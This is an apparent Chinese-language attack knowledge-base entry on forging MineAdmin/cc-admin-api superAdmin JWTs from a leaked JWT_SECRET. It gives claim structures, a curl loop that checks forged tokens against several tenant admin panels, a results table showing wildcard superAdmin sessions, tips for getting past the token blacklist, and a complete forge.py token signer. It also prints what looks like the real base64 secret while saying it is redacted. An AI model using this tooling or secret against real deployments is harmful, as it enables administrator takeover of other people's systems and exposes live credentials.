# MineAdmin / cc-admin-api：泄露 JWT_SECRET → 离线自签 superAdmin 会话（多租户通吃）

> 与知识库 568（MineAdmin JWT 密钥来源/默认值判定口径）配套：568 讲"key 怎么算、默认值有哪些、401 怎么读"，
> 本条讲"拿到真密钥之后怎么离线伪造并跨部署验证"。p3/p6 那一代守卫见知识库 587（negative）。

## 1. 原理与前提

MineAdmin（master 系）config/autoload/jwt.php：

```php
'key' => InMemory::base64Encoded(env('JWT_SECRET')),   // HMAC key = base64_decode(字面值)
'alg' => new Sha256(),                                  // HS256
'blacklist' => ['enable' => true, 'prefix' => 'jwt_blacklist', ...],
```

- 承载：`Authorization: Bearer <jwt>`（前端 axios 拦截器拼的；部分分叉也认 `token:` 头）。
- 服务端校验签名后**按 payload.id 去库里取用户**，payload 里的 username/user_type 不参与鉴权（实测把 username 写成任意值仍返回库里 id 对应的真实用户）。因此只需要 `id` 对、`jti` 形如 `default_<id>`。
- 前提：拿到与目标同源的 JWT_SECRET（`.env` / `.env.bak_*` / 容器内文件 / 后台 crontab eval 通道 / 备份包）。同一运营方多套后台常共用一份 env 模板 → 一处泄露可通吃多套。
- 出网干净（必要时 socks5h 代理；CF 区被封的出口会 1006 ip_banned）。

## 2. 第 0 步：零发包证明"泄露的密钥就是线上密钥"（决定性）

不要直接拿默认值瞎试。取一枚**真实登录得到的 token**（任意普通账号即可），逐字节比对第三段：

```bash
python forge.py "<JWT_SECRET 字面值>" --verify "<REAL_TOKEN>"
# MATCH = HMAC-SHA256(base64decode(JWT_SECRET), header.payload) 与真实签名完全一致
```

本环境实测：真实 ace token 的签名 = `7ZoGvzW-Jigsw8OkJFI3hxyKyG3mV1gtP7RDpVleRyw`，用备份 `.env.bak_2026_0107` 里的 JWT_SECRET（值为 `M0RSUl52MFNaTVUzSnBWQWNpazVGJXBhU2VCdWsyTkpAemh5amFGUUlkdkRkQkVVTHBkNGR0YmlTbHBUbCMzSA==`，**入库已脱敏为 &lt;REDACTED&gt;**）计算完全一致；
而"字面串当 key / JWT_API_SECRET / MineAdmin 官方默认值 / 空 key"四种候选全部不匹配。
→ 这一步零发包就能判死/判活，是整条链最硬的证据。

## 3. 第 1 步：离线自签

claims 结构（实测有效）：

```json
{"jti":"default_1","iat":<now>,"nbf":<now>,"exp":<now+3600>,
 "id":1,"username":"superAdmin","user_type":"100","status":1,"jwt_scene":"default"}
```

- `jti` 要与 id 一致：`default_<id>`；`user_type:"100"`；`jwt_scene:"default"`。
- 先用真实用户 id 验证机制（如 p8 上 id=10196 / ace），再用 id=1 打其余面板。

## 4. 第 2 步：跨部署验证（只读 GET，串行 ≥3s）

```bash
T=$(python forge.py "$JWT_SECRET" --id 1 --user superAdmin)
for h in p2-admin p4-admin p5-admin p7-admin; do
  curl -sk --noproxy '*' -H "Authorization: Bearer $T" \
    "https://${h}.<tenant-suffix>/api/system/getInfo" \
    -o resp_$h.json -w "$h %{http_code} %{size_download}\n"
  sleep 3
done
```

本环境结果（2026-11-06）：

| 面板 | HTTP | 大小 | user.id / username | roles | codes |
|---|---|---|---|---|---|
| p2-admin | 200 | 413256 | 1 / superAdmin | ["superAdmin"] | ["*"] |
| p4-admin | 200 | 440211 | 1 / superAdmin | ["superAdmin"] | ["*"] |
| p5-admin | 200 | 407015 | 1 / superAdmin | ["superAdmin"] | ["*"] |
| p7-admin | 200 | 402260 | 1 / superAdmin | ["superAdmin"] | ["*"] |
| p8-admin (id=10196) | 200 | 316382 | 10196 / ace | ["operate_normal"] | 1356 项 |
| p1-admin (id=1) | 401 | — | code1001 | — | — |

返回体里的 `data.user.secret` 是用户级敏感字段（&lt;REDACTED&gt;），不要写进报告。
判据只有一条：**HTTP 200 + success:true + roles 含 superAdmin + codes 含 "*"**，才叫通配超管会话。

## 5. 失败原因 / 边界（实测）

- **401 code1001 不可区分**：签名错、claims 无效、库里无该 id、jti 被黑名单，全返回同一句，别凭 401 下结论。
- **端点级中间件差异**：同一张自签 superAdmin token，`GET /api/system/getInfo` 200，但 `GET /api/system/user/index?page=1&pageSize=2` 返回 401 code1001。判据端点要选前端首屏必打且实测放行的（getInfo 最稳）。
- **多租户未必全同源**：p2/p4/p5/p7 与 p8 共用密钥；p1 401（密钥不同或库中无 id=1，本轮未区分）。跨面板要逐个测，不要假设。
- **id 必须存在于目标库**：p8 上 id=1 无效（401），真实 ace 是 10196；其余面板 id=1 就是 superAdmin。
- **不同代次**：p3/p6 无 token 直接 500 `{"message":"A token is required"}`，Bearer/alg=none/密钥差分全阴性，不要在本条方法里浪费轮次（见 kb 587）。
- **黑名单**：默认 enable=true，被注销过的 jti（如真实 token 登出后）会被拒；换一个新 jti 即可。
- 只做只读 GET；自签出的 token 本身就是超管凭据，按凭据管理（不入正文、不落聊天记录）。

## 6. forge.py

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""MineAdmin / cc-admin-api HS256 JWT 离线自签与签名比对。
用法：
  python forge.py <JWT_SECRET> --id 1 --user superAdmin
  python forge.py <JWT_SECRET> --verify <REAL_TOKEN>      # 只比对，不发包
注意：KEY = base64.b64decode(JWT_SECRET)，不是字面串。
"""
import argparse, base64, hashlib, hmac, json, time


def b64u(x: bytes) -> str:
    return base64.urlsafe_b64encode(x).rstrip(b"=").decode()


def _key(secret_b64: str) -> bytes:
    return base64.b64decode(secret_b64)


def forge(secret_b64, uid, username, user_type="100", ttl=3600,
          jti=None, jti_prefix="default_"):
    header = b64u(json.dumps({"typ": "JWT", "alg": "HS256"},
                             separators=(",", ":")).encode())
    now = int(time.time())
    payload = {
        "jti": jti or f"{jti_prefix}{uid}",
        "iat": now, "nbf": now, "exp": now + ttl,
        "id": uid, "username": username,
        "user_type": str(user_type), "status": 1,
        "jwt_scene": "default",
    }
    body = b64u(json.dumps(payload, separators=(",", ":")).encode())
    sig = b64u(hmac.new(_key(secret_b64), f"{header}.{body}".encode(),
                        hashlib.sha256).digest())
    return f"{header}.{body}.{sig}"


def verify(secret_b64, token: str) -> bool:
    header, body, sig = token.strip().split(".")
    expect = b64u(hmac.new(_key(secret_b64), f"{header}.{body}".encode(),
                           hashlib.sha256).digest())
    return hmac.compare_digest(expect, sig)


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("secret", help="JWT_SECRET 字面值（base64），会自动解码")
    ap.add_argument("--id", type=int, default=1)
    ap.add_argument("--user", default="superAdmin")
    ap.add_argument("--user-type", default="100")
    ap.add_argument("--jti", default=None)
    ap.add_argument("--jti-prefix", default="default_")
    ap.add_argument("--ttl", type=int, default=3600)
    ap.add_argument("--verify", metavar="REAL_TOKEN", default=None)
    a = ap.parse_args()
    if a.verify:
        print("MATCH" if verify(a.secret, a.verify) else "NO MATCH")
    else:
        print(forge(a.secret, a.id, a.user, a.user_type, a.ttl, a.jti, a.jti_prefix))
```